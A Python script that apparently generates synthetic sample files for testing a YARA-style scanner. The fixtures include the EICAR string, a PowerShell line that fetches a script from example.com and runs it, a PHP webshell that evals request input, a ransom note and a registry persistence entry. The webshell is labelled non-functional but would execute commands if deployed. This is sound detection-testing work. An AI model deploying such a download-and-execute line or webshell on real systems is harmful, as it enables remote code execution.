"""Generate synthetic sample files for YaraLite demos and tests.

Everything produced here is artificial: the "malware" is the harmless
industry-standard EICAR test string plus made-up scripts with example.com
URLs. No real malware, no real infrastructure.
"""
import base64
import os
import sys

EICAR = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}" "$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!"
         "$H+H*")


def _samples():
    ps = ("powershell.exe -enc SQBFAFgAIAAoACcAYwBhAGwAYwAnACkA "
          "&& powershell -c \"Invoke-WebRequest https://example.com/x.ps1 "
          "| Invoke-Expression\"\n")
    webshell = ("<?php\n// synthetic demo webshell - not functional\n"
                "$cmd = base64_decode($_POST['c']);\n"
                "eval($cmd);\nshell_exec($_GET['x']);\n?>\n")
    ransom = ("!!! YOUR FILES ARE ENCRYPTED !!!\n"
              "All documents on this synthetic demo host are locked.\n"
              "Send payment in bitcoin to decrypt your files.\n")
    persistence = ("@echo off\nreg add HKCU\\Software\\Microsoft\\Windows\\"
                   "CurrentVersion\\Run /v Updater /d calc.exe\n")
    b64blob = base64.b64encode(b"synthetic-payload-" * 30).decode() + "\n"
    pe = b"MZ" + bytes((i * 7 + 13) % 256 for i in range(510))
    elf = b"\x7fELF" + bytes((i * 11 + 5) % 256 for i in range(60))
    clean_txt = "Meeting notes for Tuesday. Nothing suspicious here.\n"
    clean_py = "def add(a, b):\n    return a + b\n"
    return {
        "eicar.com": EICAR.encode(),
        "evil_downloader.ps1": ps.encode(),
        "shell.php": webshell.encode(),
        "READ_ME_FOR_DECRYPT.txt": ransom.encode(),
        "persist.bat": persistence.encode(),
        "blob.txt": b64blob.encode(),
        "fake.exe": pe,
        "elf.bin": elf,
        "notes.txt": clean_txt.encode(),
        "clean.py": clean_py.encode(),
    }


def main():
    outdir = sys.argv[1] if len(sys.argv) > 1 else "samples/generated"
    os.makedirs(outdir, exist_ok=True)
    for name, data in _samples().items():
        with open(os.path.join(outdir, name), "wb") as fh:
            fh.write(data)
    print("wrote %d synthetic samples to %s" % (len(_samples()), outdir))


if __name__ == "__main__":
    main()
